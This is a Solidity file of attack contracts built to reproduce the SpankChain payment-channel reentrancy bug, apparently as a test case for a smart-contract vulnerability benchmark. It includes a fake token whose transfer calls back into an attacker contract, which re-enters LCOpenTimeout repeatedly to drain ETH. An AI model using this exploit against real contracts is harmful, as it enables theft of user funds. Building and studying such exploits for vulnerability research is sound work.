// Attack contracts for SpankChain reentrancy verification
// Original: experiment/smartbugs-curated/test_case/spank_chain_payment/attack.sol
pragma solidity ^0.4.23;

interface ILedgerChannel {
    function createChannel(
        bytes32 _lcID,
        address _partyI,
        uint256 _confirmTime,
        address _token,
        uint256[2] _balances
    ) external payable;

    function LCOpenTimeout(bytes32 _lcID) external;
}

contract SpankChainAttacker {
    ILedgerChannel public target;
    MaliciousToken public token;
    bytes32 public channelId;
    uint256 public attackCount = 0;
    uint256 public maxReentry = 5;

    constructor(address _target) public {
        target = ILedgerChannel(_target);
        token = new MaliciousToken(_target, this);
    }

    // 手順1: 罠を仕掛ける (ETH を設定して実行)
    function prepare() public payable {
        // IDを生成
        channelId = keccak256(abi.encodePacked(now, msg.sender));
        token.setChannelId(channelId);

        uint256[2] memory balances;
        balances[0] = msg.value; // ETH
        balances[1] = 100;       // Dummy Token Amount

        // チャネル作成
        target.createChannel.value(msg.value)(
            channelId,
            address(this),
            0, // confirmTime = 0 → LCopenTimeout = now
            address(token),
            balances
        );
    }

    // 手順2: 攻撃実行
    function execute() public {
        attackCount = 0;
        target.LCOpenTimeout(channelId);
    }

    // リエントランシーのループ
    function triggerReentrancy() public {
        if (attackCount < maxReentry) {
            attackCount++;
            target.LCOpenTimeout(channelId);
        }
    }

    // 利益回収用
    function withdraw() public {
        msg.sender.transfer(address(this).balance);
    }

    function() public payable {}
}

contract MaliciousToken {
    ILedgerChannel target;
    SpankChainAttacker attackContract;
    bytes32 channelId;
    
    constructor(address _target, address _attackContract) public {
        target = ILedgerChannel(_target);
        attackContract = SpankChainAttacker(_attackContract);
    }

    function setChannelId(bytes32 _id) public {
        channelId = _id;
    }

    // createChannel の transferFrom を通す
    function transferFrom(address _from, address _to, uint256 _value) public returns (bool) {
        return true;
    }

    // LCOpenTimeout 内の token.transfer() で呼ばれ、リエントランシーを発火
    function transfer(address _to, uint256 _value) public returns (bool) {
        attackContract.triggerReentrancy();
        return true;
    }
}
